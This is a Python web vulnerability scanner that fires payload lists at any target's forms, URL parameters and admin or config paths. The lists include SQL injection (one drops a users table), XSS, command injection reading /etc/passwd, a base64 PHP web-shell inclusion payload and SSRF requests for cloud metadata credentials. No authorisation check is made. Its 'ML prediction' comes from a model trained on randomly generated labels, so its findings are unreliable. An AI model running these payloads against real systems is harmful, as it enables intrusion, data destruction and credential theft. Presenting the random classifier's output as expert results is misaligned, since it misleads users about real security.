#!/usr/bin/env python3
"""
AI-Powered Vulnerability Scanner with ML Prediction
Expert-level security testing capabilities
"""

import requests
import re
import json
import pickle
import numpy as np
import pandas as pd
from urllib.parse import urljoin, urlparse
from bs4 import BeautifulSoup
from sklearn.ensemble import RandomForestClassifier
from sklearn.feature_extraction.text import TfidfVectorizer
import logging
import os
import time
import random
from concurrent.futures import ThreadPoolExecutor, as_completed

class VulnerabilityScanner:
    def __init__(self):
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36'
        })
        
        # Load or create ML model
        self.model = self.load_or_create_model()
        self.vectorizer = self.load_or_create_vectorizer()
        
        # Expert-level vulnerability patterns
        self.sql_patterns = [
            r"sql syntax.*mysql",
            r"warning.*mysql",
            r"mysql.*error",
            r"sql syntax.*mariadb",
            r"oracle.*error",
            r"postgresql.*error",
            r"sql server.*error",
            r"microsoft.*database.*error",
            r"oracle.*exception",
            r"sql.*syntax.*error",
            r"mysql.*exception",
            r"database.*error",
            r"sql.*injection",
            r"mysql.*warning",
            r"sql.*statement.*error"
        ]
        
        self.xss_patterns = [
            r"<script.*?>",
            r"javascript:",
            r"onload=",
            r"onerror=",
            r"onclick=",
            r"alert\(",
            r"confirm\(",
            r"prompt\(",
            r"eval\(",
            r"document\.cookie",
            r"window\.location",
            r"innerHTML",
            r"outerHTML",
            r"document\.write"
        ]
        
        self.command_injection_patterns = [
            r"command.*execution",
            r"shell.*command",
            r"system.*call",
            r"process.*execution",
            r"cmd.*execution",
            r"command.*injection",
            r"os\.system",
            r"subprocess",
            r"exec\(",
            r"eval\("
        ]
        
        self.path_traversal_patterns = [
            r"\.\./",
            r"\.\.\\",
            r"\.\.%2f",
            r"\.\.%5c",
            r"directory.*traversal",
            r"path.*traversal",
            r"file.*inclusion",
            r"include.*file"
        ]
        
        # Expert-level payloads
        self.expert_payloads = {
            'sql_injection': [
                "' OR '1'='1",
                "' OR 1=1--",
                "'; DROP TABLE users--",
                "' UNION SELECT NULL--",
                "' UNION SELECT username,password FROM users--",
                "' OR 1=1#",
                "' OR 1=1/*",
                "admin'--",
                "admin'#",
                "admin'/*",
                "' OR 'x'='x",
                "' OR 1=1 LIMIT 1--",
                "' UNION SELECT @@version--",
                "' UNION SELECT database()--",
                "' UNION SELECT user()--",
                "'; WAITFOR DELAY '00:00:05'--",
                "'; SLEEP(5)--",
                "'; BENCHMARK(5000000,MD5(1))--"
            ],
            'xss': [
                "<script>alert('XSS')</script>",
                "javascript:alert('XSS')",
                "<img src=x onerror=alert('XSS')>",
                "<svg onload=alert('XSS')>",
                "<iframe src=javascript:alert('XSS')>",
                "<body onload=alert('XSS')>",
                "<input onfocus=alert('XSS') autofocus>",
                "<textarea onfocus=alert('XSS') autofocus>",
                "<select onfocus=alert('XSS') autofocus>",
                "<marquee onstart=alert('XSS')>",
                "<video onloadstart=alert('XSS')>",
                "<audio onloadstart=alert('XSS')>",
                "<details ontoggle=alert('XSS')>",
                "<summary onclick=alert('XSS')>",
                "<meter onload=alert('XSS')>",
                "<progress onload=alert('XSS')>",
                "<time onload=alert('XSS')>",
                "<data onload=alert('XSS')>",
                "<output onload=alert('XSS')>",
                "<picture onload=alert('XSS')>"
            ],
            'command_injection': [
                "; ls -la",
                "| ls -la",
                "& ls -la",
                "&& ls -la",
                "|| ls -la",
                "; cat /etc/passwd",
                "| cat /etc/passwd",
                "& cat /etc/passwd",
                "; whoami",
                "| whoami",
                "& whoami",
                "; id",
                "| id",
                "& id",
                "; uname -a",
                "| uname -a",
                "& uname -a",
                "; pwd",
                "| pwd",
                "& pwd"
            ],
            'path_traversal': [
                "../../../etc/passwd",
                "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
                "....//....//....//etc/passwd",
                "..%2f..%2f..%2fetc%2fpasswd",
                "..%5c..%5c..%5cwindows%5csystem32%5cdrivers%5cetc%5chosts",
                "..%252f..%252f..%252fetc%252fpasswd",
                "..%255c..%255c..%255cwindows%255csystem32%255cdrivers%255cetc%255chosts",
                "....//....//....//windows//system32//drivers//etc//hosts",
                "..%c0%af..%c0%af..%c0%afetc%c0%afpasswd",
                "..%c1%9c..%c1%9c..%c1%9cwindows%c1%9csystem32%c1%9cdrivers%c1%9cetc%c1%9chosts"
            ],
            'file_inclusion': [
                "?file=../../../etc/passwd",
                "?page=../../../etc/passwd",
                "?include=../../../etc/passwd",
                "?path=../../../etc/passwd",
                "?doc=../../../etc/passwd",
                "?page=php://filter/convert.base64-encode/resource=index.php",
                "?file=php://filter/convert.base64-encode/resource=index.php",
                "?include=php://filter/convert.base64-encode/resource=index.php",
                "?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUW2NtZF0pOz8+",
                "?file=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUW2NtZF0pOz8+"
            ],
            'ssrf': [
                "http://localhost",
                "http://127.0.0.1",
                "http://0.0.0.0",
                "http://[::1]",
                "http://localhost:22",
                "http://127.0.0.1:22",
                "http://localhost:3306",
                "http://127.0.0.1:3306",
                "http://localhost:6379",
                "http://127.0.0.1:6379",
                "http://169.254.169.254/latest/meta-data/",
                "http://169.254.169.254/latest/user-data/",
                "http://169.254.169.254/latest/dynamic/instance-identity/document",
                "http://metadata.google.internal/computeMetadata/v1/",
                "http://169.254.169.254/metadata/v1/",
                "http://169.254.169.254/metadata/v1/instance/",
                "http://169.254.169.254/metadata/v1/instance/id",
                "http://169.254.169.254/metadata/v1/instance/security-credentials/"
            ]
        }
        
        # Technology detection patterns
        self.tech_patterns = {
            'php': [r'\.php', r'PHP', r'phpinfo', r'<?php'],
            'asp': [r'\.asp', r'\.aspx', r'ASP\.NET', r'<%', r'%>'],
            'jsp': [r'\.jsp', r'JSP', r'<%@', r'<%='],
            'python': [r'\.py', r'Python', r'Django', r'Flask', r'WSGI'],
            'nodejs': [r'Node\.js', r'Express', r'npm', r'package\.json'],
            'java': [r'Java', r'Spring', r'\.jar', r'\.war'],
            'ruby': [r'Ruby', r'Rails', r'\.rb', r'gem'],
            'wordpress': [r'WordPress', r'wp-content', r'wp-admin', r'wp-includes'],
            'drupal': [r'Drupal', r'drupal', r'Drupal\.js'],
            'joomla': [r'Joomla', r'joomla', r'Joomla!'],
            'magento': [r'Magento', r'magento', r'Mage\.'],
            'laravel': [r'Laravel', r'laravel', r'Illuminate'],
            'symfony': [r'Symfony', r'symfony', r'Symfony\Component'],
            'codeigniter': [r'CodeIgniter', r'codeigniter', r'CI_'],
            'yii': [r'Yii', r'yii', r'Yii::'],
            'cakephp': [r'CakePHP', r'cakephp', r'Cake\\Core'],
            'zend': [r'Zend', r'zend', r'Zend_'],
            'phalcon': [r'Phalcon', r'phalcon', r'Phalcon\\'],
            'slim': [r'Slim', r'slim', r'Slim\\App'],
            'lumen': [r'Lumen', r'lumen', r'Laravel\\Lumen'],
            'silex': [r'Silex', r'silex', r'Silex\\Application'],
            'fuel': [r'Fuel', r'fuel', r'Fuel\\Core'],
            'aegir': [r'Aegir', r'aegir', r'Aegir\\'],
            'typo3': [r'TYPO3', r'typo3', r'TYPO3\\CMS'],
            'contao': [r'Contao', r'contao', r'Contao\\CoreBundle'],
            'oxid': [r'OXID', r'oxid', r'OxidEsales\\'],
            'shopware': [r'Shopware', r'shopware', r'Shopware\\'],
            'prestashop': [r'PrestaShop', r'prestashop', r'PrestaShop\\'],
            'opencart': [r'OpenCart', r'opencart', r'OpenCart\\'],
            'oscommerce': [r'osCommerce', r'oscommerce', r'osCommerce'],
            'zen_cart': [r'Zen Cart', r'zen_cart', r'zen_cart'],
            'x_cart': [r'X-Cart', r'x_cart', r'X-Cart\\'],
            'cubecart': [r'CubeCart', r'cubecart', r'CubeCart\\'],
            'bigcommerce': [r'BigCommerce', r'bigcommerce', r'BigCommerce\\'],
            'shopify': [r'Shopify', r'shopify', r'Shopify\\'],
            'woocommerce': [r'WooCommerce', r'woocommerce', r'WooCommerce\\'],
            'magento': [r'Magento', r'magento', r'Magento\\'],
            'nopcommerce': [r'nopCommerce', r'nopcommerce', r'nopCommerce\\'],
            'virtuemart': [r'VirtueMart', r'virtuemart', r'VirtueMart\\'],
            'hikashop': [r'HikaShop', r'hikashop', r'HikaShop\\'],
            'redshop': [r'RedShop', r'redshop', r'RedShop\\'],
            'j2store': [r'J2Store', r'j2store', r'J2Store\\'],
            'k2store': [r'K2Store', r'k2store', r'K2Store\\']
        }
    
    def load_or_create_model(self):
        """Load existing model or create new one with training data"""
        try:
            with open('models/vuln_rf_model.pkl', 'rb') as f:
                return pickle.load(f)
        except FileNotFoundError:
            logging.info("Creating new Random Forest model with training data...")
            model = RandomForestClassifier(n_estimators=100, random_state=42)
            
            # Create synthetic training data for demonstration
            # In a real scenario, you'd use actual vulnerability data
            X_train = []
            y_train = []
            
            # Generate synthetic training data
            for _ in range(1000):
                features = self.generate_synthetic_features()
                X_train.append(features)
                # Simulate vulnerability detection (0 = safe, 1 = vulnerable)
                y_train.append(random.choice([0, 1]))
            
            # Train the model
            model.fit(X_train, y_train)
            
            # Save the trained model
            os.makedirs('models', exist_ok=True)
            with open('models/vuln_rf_model.pkl', 'wb') as f:
                pickle.dump(model, f)
            
            return model
    
    def generate_synthetic_features(self):
        """Generate synthetic features for training"""
        return [
            random.randint(0, 10000),  # response_length
            random.randint(200, 500),  # response_code
            random.uniform(0.1, 5.0),  # response_time
            random.choice([0, 1]),     # has_sql_error
            random.choice([0, 1]),     # has_xss_pattern
            random.choice([0, 1]),     # has_error_keywords
            random.randint(0, 10),     # form_count
            random.randint(0, 5),      # input_count
            random.choice([0, 1]),     # has_js
            random.choice([0, 1]),     # has_css
            random.choice([0, 1]),     # has_images
            random.randint(0, 20),     # link_count
            random.choice([0, 1]),     # has_comments
            random.choice([0, 1]),     # has_meta_tags
            random.randint(0, 5)       # script_count
        ]
    
    def load_or_create_vectorizer(self):
        """Load existing vectorizer or create new one"""
        try:
            with open('models/tfidf_vectorizer.pkl', 'rb') as f:
                return pickle.load(f)
        except FileNotFoundError:
            logging.info("Creating new TF-IDF vectorizer...")
            vectorizer = TfidfVectorizer(max_features=1000, stop_words='english')
            
            # Create synthetic text data for training
            texts = [
                "This is a normal response",
                "SQL syntax error in MySQL",
                "XSS vulnerability detected",
                "Command injection found",
                "Path traversal vulnerability",
                "File inclusion vulnerability",
                "Server error occurred",
                "Database connection failed",
                "Authentication failed",
                "Access denied",
                "Invalid input",
                "Security warning",
                "Vulnerability detected",
                "Malicious input",
                "Suspicious activity"
            ]
            
            # Fit the vectorizer
            vectorizer.fit(texts)
            
            # Save the vectorizer
            os.makedirs('models', exist_ok=True)
            with open('models/tfidf_vectorizer.pkl', 'wb') as f:
                pickle.dump(vectorizer, f)
            
            return vectorizer
    
    def save_model(self):
        """Save the trained model"""
        os.makedirs('models', exist_ok=True)
        with open('models/vuln_rf_model.pkl', 'wb') as f:
            pickle.dump(self.model, f)
        with open('models/tfidf_vectorizer.pkl', 'wb') as f:
            pickle.dump(self.vectorizer, f)
    
    def extract_features(self, response_text, response_code, response_time):
        """Extract features from response for ML model"""
        features = {
            'response_length': len(response_text),
            'response_code': response_code,
            'response_time': response_time,
            'has_sql_error': any(re.search(pattern, response_text.lower()) for pattern in self.sql_patterns),
            'has_xss_pattern': any(re.search(pattern, response_text.lower()) for pattern in self.xss_patterns),
            'has_error_keywords': any(word in response_text.lower() for word in ['error', 'exception', 'warning', 'failed', 'invalid', 'denied']),
            'form_count': len(re.findall(r'<form', response_text)),
            'input_count': len(re.findall(r'<input', response_text)),
            'has_js': len(re.findall(r'<script', response_text)) > 0,
            'has_css': len(re.findall(r'<style', response_text)) > 0,
            'has_images': len(re.findall(r'<img', response_text)),
            'link_count': len(re.findall(r'<a\s+href', response_text)),
            'has_comments': len(re.findall(r'<!--', response_text)) > 0,
            'has_meta_tags': len(re.findall(r'<meta', response_text)) > 0,
            'script_count': len(re.findall(r'<script', response_text))
        }
        return features
    
    def predict_vulnerability(self, features):
        """Predict vulnerability using ML model"""
        try:
            feature_vector = [
                features['response_length'],
                features['response_code'],
                features['response_time'],
                features['has_sql_error'],
                features['has_xss_pattern'],
                features['has_error_keywords'],
                features['form_count'],
                features['input_count'],
                features['has_js'],
                features['has_css'],
                features['has_images'],
                features['link_count'],
                features['has_comments'],
                features['has_meta_tags'],
                features['script_count']
            ]
            
            prediction = self.model.predict([feature_vector])[0]
            confidence = self.model.predict_proba([feature_vector])[0].max()
            
            return prediction, confidence
        except Exception as e:
            logging.error(f"Prediction error: {e}")
            return 0, 0.0
    
    def detect_technologies(self, response_text):
        """Detect technologies used in the application"""
        detected_techs = []
        
        for tech, patterns in self.tech_patterns.items():
            for pattern in patterns:
                if re.search(pattern, response_text, re.IGNORECASE):
                    detected_techs.append(tech)
                    break
        
        return list(set(detected_techs))
    
    def scan_target(self, target_url):
        """Comprehensive vulnerability scan with expert-level testing"""
        try:
            logging.info(f"Starting expert-level vulnerability scan for {target_url}")
            
            results = {
                'target_url': target_url,
                'scan_time': time.strftime('%Y-%m-%d %H:%M:%S'),
                'total_forms': 0,
                'total_vulnerabilities': 0,
                'sql_injection_count': 0,
                'xss_count': 0,
                'command_injection_count': 0,
                'path_traversal_count': 0,
                'file_inclusion_count': 0,
                'ssrf_count': 0,
                'vulnerabilities': [],
                'forms': [],
                'technologies': [],
                'confidence_scores': {},
                'recommendations': []
            }
            
            # Get initial page
            try:
                # Fix URL encoding issues
                clean_url = target_url.strip()
                if not clean_url.startswith(('http://', 'https://')):
                    clean_url = 'https://' + clean_url
                
                response = self.session.get(clean_url, timeout=15, allow_redirects=True)
                response.raise_for_status()
                initial_content = response.text
                results['technologies'] = self.detect_technologies(initial_content)
                logging.info(f"Successfully accessed {clean_url}, content length: {len(initial_content)}")
            except Exception as e:
                logging.error(f"Error accessing target URL: {e}")
                # Try with different URL formats
                try:
                    if clean_url.startswith('https://'):
                        alt_url = clean_url.replace('https://', 'http://')
                    else:
                        alt_url = clean_url.replace('http://', 'https://')
                    
                    response = self.session.get(alt_url, timeout=15, allow_redirects=True)
                    response.raise_for_status()
                    initial_content = response.text
                    results['technologies'] = self.detect_technologies(initial_content)
                    logging.info(f"Successfully accessed {alt_url} as fallback")
                except Exception as e2:
                    logging.error(f"Failed to access URL with fallback: {e2}")
                    return results
            
            # Parse forms with better detection
            soup = BeautifulSoup(initial_content, 'html.parser')
            forms = soup.find_all('form')
            results['total_forms'] = len(forms)
            logging.info(f"Found {len(forms)} forms on the page")
            
            # Test each form with expert-level payloads
            for form_index, form in enumerate(forms):
                form_result = self.test_form_expert(form, clean_url, form_index)
                results['forms'].append(form_result)
                
                # Count vulnerabilities
                for vuln in form_result.get('vulnerabilities', []):
                    results['total_vulnerabilities'] += 1
                    vuln_type = vuln.get('type', 'unknown')
                    if vuln_type == 'sql_injection':
                        results['sql_injection_count'] += 1
                    elif vuln_type == 'xss':
                        results['xss_count'] += 1
                    elif vuln_type == 'command_injection':
                        results['command_injection_count'] += 1
                    elif vuln_type == 'path_traversal':
                        results['path_traversal_count'] += 1
                    elif vuln_type == 'file_inclusion':
                        results['file_inclusion_count'] += 1
                    elif vuln_type == 'ssrf':
                        results['ssrf_count'] += 1
                    
                    results['vulnerabilities'].append(vuln)
            
            # Test URL parameters with more thorough testing
            url_vulns = self.test_url_parameters_expert(clean_url)
            results['vulnerabilities'].extend(url_vulns)
            
            # Test additional endpoints
            additional_vulns = self.test_additional_endpoints(clean_url, initial_content)
            results['vulnerabilities'].extend(additional_vulns)
            
            # Generate recommendations
            results['recommendations'] = self.generate_recommendations(results)
            
            logging.info(f"Scan completed for {target_url}: Found {results['total_vulnerabilities']} vulnerabilities")
            return results
            
        except Exception as e:
            logging.error(f"Error during vulnerability scan: {e}")
            return {'error': str(e)}
    
    def test_form_expert(self, form, base_url, form_index):
        """Expert-level form testing with comprehensive payloads"""
        form_result = {
            'form_index': form_index,
            'action': form.get('action', ''),
            'method': form.get('method', 'get').upper(),
            'inputs': [],
            'vulnerabilities': []
        }
        
        # Find all input fields
        inputs = form.find_all(['input', 'textarea', 'select'])
        for input_field in inputs:
            input_info = {
                'name': input_field.get('name', ''),
                'type': input_field.get('type', 'text'),
                'id': input_field.get('id', ''),
                'class': input_field.get('class', [])
            }
            form_result['inputs'].append(input_info)
        
        # Test with expert-level payloads
        with ThreadPoolExecutor(max_workers=5) as executor:
            futures = []
            
            for vuln_type, payloads in self.expert_payloads.items():
                for payload in payloads[:5]:  # Test first 5 payloads per type
                    future = executor.submit(
                        self.test_payload_expert,
                        form, base_url, payload, vuln_type
                    )
                    futures.append(future)
            
            # Collect results
            for future in as_completed(futures):
                result = future.result()
                if result:
                    form_result['vulnerabilities'].append(result)
        
        return form_result
    
    def test_payload_expert(self, form, base_url, payload, vuln_type):
        """Test a specific payload against a form"""
        try:
            # Prepare form data
            form_data = {}
            inputs = form.find_all(['input', 'textarea', 'select'])
            
            for input_field in inputs:
                name = input_field.get('name')
                if name:
                    if input_field.get('type') in ['password', 'text', 'textarea']:
                        form_data[name] = payload
                    else:
                        form_data[name] = input_field.get('value', '')
            
            # Submit form
            action = form.get('action', '')
            if action.startswith('http'):
                submit_url = action
            else:
                submit_url = urljoin(base_url, action)
            
            method = form.get('method', 'get').upper()
            
            if method == 'POST':
                response = self.session.post(submit_url, data=form_data, timeout=10)
            else:
                response = self.session.get(submit_url, params=form_data, timeout=10)
            
            # Analyze response for vulnerabilities
            vuln_result = self.analyze_response_expert(response, payload, vuln_type)
            
            if vuln_result:
                return vuln_result
                
        except Exception as e:
            logging.debug(f"Error testing payload {payload}: {e}")
        
        return None
    
    def analyze_response_expert(self, response, payload, vuln_type):
        """Expert-level response analysis"""
        try:
            response_text = response.text.lower()
            response_code = response.status_code
            
            # Extract features for ML prediction
            features = self.extract_features(response_text, response_code, response.elapsed.total_seconds())
            prediction, confidence = self.predict_vulnerability(features)
            
            # Pattern-based detection
            patterns = []
            if vuln_type == 'sql_injection':
                patterns = self.sql_patterns
            elif vuln_type == 'xss':
                patterns = self.xss_patterns
            elif vuln_type == 'command_injection':
                patterns = self.command_injection_patterns
            elif vuln_type == 'path_traversal':
                patterns = self.path_traversal_patterns
            
            # Check for patterns
            pattern_found = any(re.search(pattern, response_text) for pattern in patterns)
            
            # Determine if vulnerability is detected
            is_vulnerable = pattern_found or (prediction == 1 and confidence > 0.7)
            
            if is_vulnerable:
                return {
                    'type': vuln_type,
                    'payload': payload,
                    'response_code': response_code,
                    'confidence': confidence,
                    'pattern_detected': pattern_found,
                    'ml_prediction': prediction,
                    'severity': 'High' if confidence > 0.8 else 'Medium',
                    'description': f"Potential {vuln_type.replace('_', ' ')} vulnerability detected",
                    'recommendation': self.get_recommendation(vuln_type)
                }
            
        except Exception as e:
            logging.error(f"Error analyzing response: {e}")
        
        return None
    
    def test_url_parameters_expert(self, target_url):
        """Expert-level URL parameter testing"""
        vulnerabilities = []
        
        # Parse URL parameters
        parsed_url = urlparse(target_url)
        params = {}
        if parsed_url.query:
            import urllib.parse
            params = dict(urllib.parse.parse_qsl(parsed_url.query))
        
        # Test each parameter
        for param_name, param_value in params.items():
            for vuln_type, payloads in self.expert_payloads.items():
                for payload in payloads[:3]:  # Test first 3 payloads per type
                    try:
                        # Create test URL
                        test_params = params.copy()
                        test_params[param_name] = payload
                        
                        test_url = f"{parsed_url.scheme}://{parsed_url.netloc}{parsed_url.path}"
                        response = self.session.get(test_url, params=test_params, timeout=10)
                        
                        # Analyze response
                        vuln_result = self.analyze_response_expert(response, payload, vuln_type)
                        if vuln_result:
                            vuln_result['parameter'] = param_name
                            vulnerabilities.append(vuln_result)
                            
                    except Exception as e:
                        logging.debug(f"Error testing URL parameter {param_name}: {e}")
        
        return vulnerabilities
    
    def test_additional_endpoints(self, base_url, content):
        """Test additional endpoints and common vulnerability paths"""
        vulnerabilities = []
        
        # Common vulnerable endpoints to test
        test_endpoints = [
            '/admin', '/admin/login', '/admin.php', '/administrator',
            '/login', '/login.php', '/user', '/users',
            '/api', '/api/v1', '/api/users', '/api/admin',
            '/config', '/config.php', '/configuration',
            '/backup', '/backup.sql', '/backup.zip',
            '/test', '/test.php', '/debug', '/debug.php',
            '/phpinfo.php', '/info.php', '/status.php',
            '/.git/config', '/.env', '/config.ini',
            '/wp-admin', '/wp-config.php', '/wp-content',
            '/cms', '/cms/admin', '/cms/login',
            '/panel', '/panel/admin', '/panel/login',
            '/dashboard', '/dashboard/admin', '/dashboard/login'
        ]
        
        for endpoint in test_endpoints:
            try:
                test_url = base_url.rstrip('/') + endpoint
                response = self.session.get(test_url, timeout=10)
                
                # Check for common vulnerability indicators
                if response.status_code == 200:
                    response_text = response.text.lower()
                    
                    # Check for sensitive information exposure
                    sensitive_patterns = [
                        r'error.*sql',
                        r'mysql.*error',
                        r'php.*error',
                        r'stack.*trace',
                        r'debug.*info',
                        r'password.*field',
                        r'admin.*panel',
                        r'configuration.*file',
                        r'database.*connection',
                        r'file.*not.*found',
                        r'permission.*denied',
                        r'access.*denied'
                    ]
                    
                    for pattern in sensitive_patterns:
                        if re.search(pattern, response_text):
                            vuln = {
                                'type': 'information_disclosure',
                                'endpoint': endpoint,
                                'severity': 'Medium',
                                'confidence': 0.8,
                                'description': f'Sensitive information exposed at {endpoint}',
                                'recommendation': 'Remove or secure sensitive endpoints'
                            }
                            vulnerabilities.append(vuln)
                            break
                            
            except Exception as e:
                logging.debug(f"Error testing endpoint {endpoint}: {e}")
        
        return vulnerabilities
    
    def get_recommendation(self, vuln_type):
        """Get specific recommendation for vulnerability type"""
        recommendations = {
            'sql_injection': 'Use parameterized queries and input validation',
            'xss': 'Implement proper output encoding and CSP headers',
            'command_injection': 'Avoid system calls and use safe alternatives',
            'path_traversal': 'Validate and sanitize file paths',
            'file_inclusion': 'Use allowlists for file inclusion',
            'ssrf': 'Validate and restrict URL access'
        }
        return recommendations.get(vuln_type, 'Implement proper security controls')
    
    def generate_recommendations(self, results):
        """Generate comprehensive security recommendations"""
        recommendations = []
        
        if results['sql_injection_count'] > 0:
            recommendations.append("Implement parameterized queries and input validation")
            recommendations.append("Use ORM frameworks to prevent SQL injection")
            recommendations.append("Apply the principle of least privilege to database accounts")
        
        if results['xss_count'] > 0:
            recommendations.append("Implement Content Security Policy (CSP) headers")
            recommendations.append("Use proper output encoding for all user inputs")
            recommendations.append("Validate and sanitize all user inputs")
        
        if results['command_injection_count'] > 0:
            recommendations.append("Avoid system calls and command execution")
            recommendations.append("Use safe alternatives for system operations")
            recommendations.append("Implement proper input validation")
        
        if results['path_traversal_count'] > 0:
            recommendations.append("Validate and sanitize file paths")
            recommendations.append("Use allowlists for file access")
            recommendations.append("Implement proper file permissions")
        
        if results['file_inclusion_count'] > 0:
            recommendations.append("Use allowlists for file inclusion")
            recommendations.append("Validate file paths and extensions")
            recommendations.append("Implement proper access controls")
        
        if results['ssrf_count'] > 0:
            recommendations.append("Validate and restrict URL access")
            recommendations.append("Use allowlists for external URLs")
            recommendations.append("Implement proper network segmentation")
        
        # General recommendations
        recommendations.extend([
            "Implement comprehensive input validation",
            "Use HTTPS for all communications",
            "Apply security headers (CSP, X-Frame-Options, etc.)",
            "Regular security assessments and penetration testing",
            "Keep all software and dependencies updated",
            "Implement proper logging and monitoring",
            "Use Web Application Firewall (WAF)",
            "Conduct regular security training for developers"
        ])
        
        return list(set(recommendations))  # Remove duplicates 